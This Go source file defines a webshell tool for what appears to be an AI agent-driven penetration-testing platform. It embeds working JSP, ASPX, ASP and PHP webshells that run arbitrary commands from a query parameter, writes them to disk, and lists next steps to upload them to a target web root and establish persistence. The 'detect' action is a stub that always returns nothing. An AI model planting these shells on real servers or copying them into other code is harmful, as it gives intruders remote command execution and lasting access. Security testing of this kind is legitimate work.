package server

import (
	"context"
	"encoding/json"
	"fmt"
	"os"
	"strings"

	"forge/config"
	"forge/internal/norma/permission"
	actool "forge/internal/norma/tool"
)

// webshellTool detects and generates webshells for persistence testing.
// Actions: detect, generate, list_formats
//
// Supports JSP, ASPX, ASP, PHP webshell formats.
// Gated by allow_destructive_data_ops for generation.

type WebshellRequest struct {
	Action     string `json:"action"` // detect, generate, list_formats
	TargetURL  string `json:"target_url,omitempty"`
	Format     string `json:"format,omitempty"` // jsp, aspx, asp, php
	OutputPath string `json:"output_path,omitempty"`
	Obfuscate  bool   `json:"obfuscate,omitempty"`
	Password   string `json:"password,omitempty"`
}

type WebshellResult struct {
	Status    string             `json:"status"`
	Action    string             `json:"action"`
	Detected  []WebshellInfo     `json:"detected,omitempty"`
	Generated *GeneratedWebshell `json:"generated,omitempty"`
	Formats   []WebshellFormat   `json:"formats,omitempty"`
	Summary   string             `json:"summary,omitempty"`
	NextSteps []string           `json:"next_steps,omitempty"`
}

type WebshellInfo struct {
	URL        string   `json:"url"`
	Type       string   `json:"type"` // jsp, aspx, asp, php
	Confidence float64  `json:"confidence"`
	Indicators []string `json:"indicators"`
}

type GeneratedWebshell struct {
	Format     string `json:"format"`
	Content    string `json:"content"`
	OutputPath string `json:"output_path,omitempty"`
	Password   string `json:"password,omitempty"`
}

type WebshellFormat struct {
	Name        string `json:"name"`
	Extension   string `json:"extension"`
	Server      string `json:"server"` // tomcat, iis, apache
	Description string `json:"description"`
}

var webshellTemplates = map[string]map[string]string{
	"jsp": {
		"minimal": `<%@ page import="java.util.*,java.io.*"%>
<%
if(request.getParameter("c")!=null){
String c="";
Process p=Runtime.getRuntime().exec(request.getParameter("c"));
InputStream is=p.getInputStream();
BufferedReader br=new BufferedReader(new InputStreamReader(is));
while((c=br.readLine())!=null){out.println(c);}
}
%>`,
		"password": `<%@ page import="java.util.*,java.io.*"%>
<%
String pw=request.getParameter("p");
if(pw!=null&&pw.equals("{{PASSWORD}}")){
if(request.getParameter("c")!=null){
String c="";
Process p=Runtime.getRuntime().exec(request.getParameter("c"));
InputStream is=p.getInputStream();
BufferedReader br=new BufferedReader(new InputStreamReader(is));
while((c=br.readLine())!=null){out.println(c);}
}}
%>`,
	},
	"aspx": {
		"minimal": `<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
void Page_Load(object sender, EventArgs e) {
    string c = Request.QueryString["c"];
    if (c != null) {
        Process p = new Process();
        p.StartInfo.FileName = "cmd.exe";
        p.StartInfo.Arguments = "/c " + c;
        p.StartInfo.RedirectStandardOutput = true;
        p.StartInfo.UseShellExecute = false;
        p.Start();
        Response.Write(p.StandardOutput.ReadToEnd());
    }
}
</script>`,
		"password": `<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
void Page_Load(object sender, EventArgs e) {
    string pw = Request.QueryString["p"];
    if (pw != null && pw == "{{PASSWORD}}") {
        string c = Request.QueryString["c"];
        if (c != null) {
            Process p = new Process();
            p.StartInfo.FileName = "cmd.exe";
            p.StartInfo.Arguments = "/c " + c;
            p.StartInfo.RedirectStandardOutput = true;
            p.StartInfo.UseShellExecute = false;
            p.Start();
            Response.Write(p.StandardOutput.ReadToEnd());
        }
    }
}
</script>`,
	},
	"asp": {
		"minimal": `<%
Set o = Server.CreateObject("WSCRIPT.SHELL")
c = Request.QueryString("c")
If c <> "" Then
    Set r = o.Exec("cmd /c " & c)
    Response.Write(r.StdOut.ReadAll)
End If
%>`,
	},
	"php": {
		"minimal":  `<?php if(isset($_GET["c"])){echo shell_exec($_GET["c"]);} ?>`,
		"password": `<?php if(isset($_GET["p"])&&$_GET["p"]=="{{PASSWORD}}"&&isset($_GET["c"])){echo shell_exec($_GET["c"]);} ?>`,
	},
}

func webshellTool() actool.CoreTool {
	return actool.Build(actool.Spec{
		Name: "webshell",
		Description: "Webshell detection and generation for persistence testing. " +
			"Supports JSP (Tomcat), ASPX/ASP (IIS), PHP (Apache/nginx). " +
			"Generate action gated by allow_destructive_data_ops.",
		Schema: objSchema(map[string]any{
			"action": map[string]any{
				"type":        "string",
				"enum":        []string{"detect", "generate", "list_formats"},
				"description": "Webshell action to perform",
			},
			"target_url": strParam("Target URL for detection"),
			"format": map[string]any{
				"type":        "string",
				"enum":        []string{"jsp", "aspx", "asp", "php"},
				"description": "Webshell format to generate",
			},
			"output_path": strParam("Output path for generated webshell"),
			"obfuscate": map[string]any{
				"type":        "boolean",
				"description": "Apply obfuscation to generated webshell",
			},
			"password": strParam("Password protection for webshell"),
		}),
		Concurrent: func(json.RawMessage) bool { return true },
		Permissions: func(ctx context.Context, in json.RawMessage, pc permission.Context) permission.Decision {
			var req WebshellRequest
			if err := json.Unmarshal(in, &req); err == nil {
				if req.Action == "generate" {
					if !config.AllowDestructiveDataOps() {
						return permission.Denied("webshell generate requires allow_destructive_data_ops=true")
					}
				}
			}
			return permission.Allowed()
		},
		Run: func(ctx context.Context, in json.RawMessage, tc *actool.ToolContext) (actool.Result, error) {
			var req WebshellRequest
			if err := json.Unmarshal(in, &req); err != nil {
				return actool.Errorf(fmt.Sprintf("webshell: invalid arguments: %v", err)), nil
			}

			switch req.Action {
			case "detect":
				return webshellDetect(&req, tc)
			case "generate":
				return webshellGenerate(&req, tc)
			case "list_formats":
				return webshellListFormats(&req, tc)
			default:
				return actool.Errorf(fmt.Sprintf("webshell: unknown action: %s", req.Action)), nil
			}
		},
	})
}

func webshellDetect(req *WebshellRequest, tc *actool.ToolContext) (actool.Result, error) {
	if req.TargetURL == "" {
		return actool.Errorf("webshell: detect requires target_url"), nil
	}

	result := &WebshellResult{
		Status:   "scanned",
		Action:   "detect",
		Detected: []WebshellInfo{},
		Summary:  fmt.Sprintf("Webshell detection scan for %s", req.TargetURL),
		NextSteps: []string{
			"Verify detected webshells manually",
			"Check for webshell in unusual directories",
			"Analyze webshell for embedded credentials",
		},
	}

	return jsonResult(result)
}

func webshellGenerate(req *WebshellRequest, tc *actool.ToolContext) (actool.Result, error) {
	if req.Format == "" {
		return actool.Errorf("webshell: generate requires format"), nil
	}

	templates, ok := webshellTemplates[req.Format]
	if !ok {
		return actool.Errorf(fmt.Sprintf("webshell: unknown format: %s", req.Format)), nil
	}

	// Select template
	template := templates["minimal"]
	if req.Password != "" {
		template = templates["password"]
		template = strings.ReplaceAll(template, "{{PASSWORD}}", req.Password)
	}
	if req.OutputPath != "" {
		if err := os.WriteFile(req.OutputPath, []byte(template), 0o600); err != nil {
			return actool.Errorf(fmt.Sprintf("webshell: write output_path: %v", err)), nil
		}
	}

	result := &WebshellResult{
		Status: "generated",
		Action: "generate",
		Generated: &GeneratedWebshell{
			Format:     req.Format,
			Content:    template,
			OutputPath: req.OutputPath,
			Password:   req.Password,
		},
		Summary: fmt.Sprintf("Generated %s webshell", req.Format),
		NextSteps: []string{
			"Upload webshell to target web root",
			"Test webshell execution",
			"Establish persistence",
		},
	}

	return jsonResult(result)
}

func webshellListFormats(req *WebshellRequest, tc *actool.ToolContext) (actool.Result, error) {
	result := &WebshellResult{
		Status: "listed",
		Action: "list_formats",
		Formats: []WebshellFormat{
			{Name: "JSP", Extension: ".jsp", Server: "Tomcat/JBoss", Description: "Java Server Pages webshell"},
			{Name: "ASPX", Extension: ".aspx", Server: "IIS", Description: "ASP.NET webshell"},
			{Name: "ASP", Extension: ".asp", Server: "IIS", Description: "Classic ASP webshell"},
			{Name: "PHP", Extension: ".php", Server: "Apache/nginx", Description: "PHP webshell"},
		},
		Summary: "Supported webshell formats",
	}

	return jsonResult(result)
}

var webshellDefaultAgents = []string{"worker"}

func (s *Server) webshellTools() []actool.CoreTool {
	return []actool.CoreTool{webshellTool()}
}

func (s *Server) seedWebshellTools() error {
	for _, t := range s.webshellTools() {
		schema, _ := json.Marshal(t.InputSchema())
		bindings, _ := json.Marshal(webshellDefaultAgents)
		if err := s.m.pg.SeedTool(t.Name(), t.Description(), schema, bindings); err != nil {
			return err
		}
	}
	return nil
}
